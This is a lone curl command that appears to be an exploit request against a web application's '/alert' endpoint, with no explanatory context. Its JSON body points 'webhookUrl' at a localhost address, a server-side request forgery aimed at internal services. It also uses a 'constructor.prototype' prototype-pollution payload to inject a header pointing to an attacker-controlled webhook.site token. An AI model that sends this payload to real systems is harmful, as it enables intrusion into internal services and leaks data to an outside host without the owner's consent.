curl -sS -k -X POST 'https://<instance>/alert' \
  -H 'Content-Type: application/json' \
  --data-binary '{
    "title":"x",
    "message":"y",
    "severity":"INFO",
    "webhookUrl":"http://127.0.0.1:6767/",
    "constructor":{
      "prototype":{
        "headers":{
          "x-remote":"https://webhook.site/<our-token>"
        }
      }
    }
  }'
